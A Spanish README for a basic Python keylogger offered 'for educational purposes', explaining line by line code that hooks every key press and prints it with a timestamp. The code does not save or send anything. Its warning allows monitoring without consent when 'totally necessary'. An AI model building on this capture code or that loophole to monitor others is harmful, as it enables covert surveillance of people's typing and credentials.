 Keylogger Educativo

Descripción
Keylogger básico implementado en Python para fines educativos. Demuestra cómo los keyloggers pueden capturar entradas de teclado y los riesgos de seguridad asociados.

Advertencia de Uso
SOLO PARA FINES EDUCATIVOS
- Usar únicamente en sistemas propios.
- Nunca monitorices dispositivos sin consentimiento a menos que sea totalmente necesario.
- Este código es para aprendizaje en ciberseguridad.

Instalación

-Clona el repositorio.
- En caso de no poder simplemente copiar y pegar el codigo.


Que hace el codigo?
import keyboard - Usa la librería para detectar teclas

from datetime import datetime - Para saber la hora actual

def teclas(event): - Función que se ejecuta con cada tecla

hora = datetime.now().strftime("%H:%M:%S") - Obtiene la hora actual

tecla = event.name - Saca el nombre de la tecla presionada

if len(tecla) > 1: - Si es tecla especial (enter, ctrl, etc.)

tecla = f"[{tecla.upper()}]" - Le pone [CORCHETES] a teclas especiales

linea = f"{hora} - {tecla}\n" - Formatea la línea con hora y tecla

print(f"Grabado: {tecla} a las {hora}") - Solo muestra en pantalla, no guarda

print("Keylogger activo...") - Mensaje de inicio

print(f"\n--- Empezó: {datetime.now()} ---\n") - Solo muestra en pantalla

keyboard.on_press(teclas) - Conecta la función al evento de teclas

keyboard.wait() - Mantiene el programa ejecutándose

except KeyboardInterrupt: - Detecta cuando presionas CTRL+C

print("\nParando...") - Mensaje de fin